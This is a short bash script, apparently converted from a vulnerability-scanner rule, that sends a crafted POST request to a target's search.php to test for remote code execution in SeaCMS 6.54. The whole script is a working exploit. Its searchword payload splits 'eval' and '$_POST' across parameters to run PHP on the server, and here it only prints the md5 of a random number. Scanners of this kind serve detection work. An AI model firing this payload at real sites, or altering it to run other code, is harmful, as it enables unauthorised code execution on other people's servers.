#!/bin/bash
# Converted from pocs\seacms-v654-rce.yml

rand=$(( $RANDOM % (2100000000 - 2000000000) + 2000000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/search.php" "searchtype=5&searchword={if{searchpage:year}&year=:e{searchpage:area}}&area=v{searchpage:letter}&letter=al{searchpage:lang}&yuyan=(join{searchpage:jq}&jq=($_P{searchpage:ver}&&ver=OST[9]))&9[]=prin&9[]=tf(md5($rand));"
